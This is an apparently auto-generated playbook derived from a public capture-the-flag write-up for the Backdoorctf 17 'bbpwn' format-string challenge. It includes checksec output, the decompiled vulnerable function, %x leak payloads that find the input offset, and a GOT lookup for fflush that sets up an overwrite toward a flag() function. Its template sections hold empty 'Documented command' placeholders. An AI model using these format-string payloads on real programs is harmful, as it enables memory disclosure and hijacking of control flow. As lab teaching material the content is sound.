# Backdoorctf 17 bbpwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6A7332F6D4127F66`
> Repository: guyinatuxedo/nightmare
> Original path: modules/10-fmt_strings/backdoor17_bbpwn/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/10-fmt_strings/backdoor17_bbpwn/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Backdoorctf 17 bbpwn.

## Concept

Public write-up for Backdoorctf 17 bbpwn.

## Objective

Reproduce the documented solution for Backdoorctf 17 bbpwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, objdump, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
./32_new
Hello baby pwner, whats your name?
guyinatuxedo
Ok cool, soon we will know whether you pwned it or not. Till then Bye guyinatuxedo
file 32_new
32_new: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-, for GNU/Linux 2.6.32, BuildID[sha1]=da5e14c668579652906e8dd34223b8b5aa3becf8, not stripped
pwn checksec 32_new
[*] '/Hackery/pod/modules/fmt_strings/backdoor17_bbpwn/32_new'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
void main(void)

{
  char name [200];
  char message [300];
 
  puts("Hello baby pwner, whats your name?");
  fflush(stdout);
  fgets(name,200,stdin);
  fflush(stdin);
  sprintf(message,"Ok cool, soon we will know whether you pwned it or not. Till then Bye %s",name);
  fflush(stdout);
  printf(message);
  fflush(stdout);
                    /* WARNING: Subroutine does not return */
  exit(1);
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./32_new
Hello baby pwner, whats your name?
%x.%x.%x.%x
Ok cool, soon we will know whether you pwned it or not. Till then Bye 8048914.ffab2f78.ffab2fcc.f7fa0289
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
./32_new
Hello baby pwner, whats your name?
000011112222.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x
Ok cool, soon we will know whether you pwned it or not. Till then Bye 000011112222.8048914.ff8b05c8.ff8b061c.f7f7a289.38c.f7bee794.ff8b0874.f7f6a3d0.f7f7a73d.30303030.31313131.32323232.2e78252e.252e7825.78252e78.2e78252e.252e7825.78252e78.2e78252e.252e7825
./32_new
Hello baby pwner, whats your name?
000011112222.%10$x.%11$x.%12$x
Ok cool, soon we will know whether you pwned it or not. Till then Bye 000011112222.30303030.31313131.32323232
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
/* WARNING: Unknown calling convention yet parameter storage is locked */
/* flag() */

void flag(void)

{
  system("cat flag.txt");
  return;
}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
objdump -R 32_new | grep fflush
0804a028 R_386_JUMP_SLOT   fflush@GLIBC_2.0
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/10-fmt_strings/backdoor17_bbpwn/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/10-fmt_strings/backdoor17_bbpwn/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
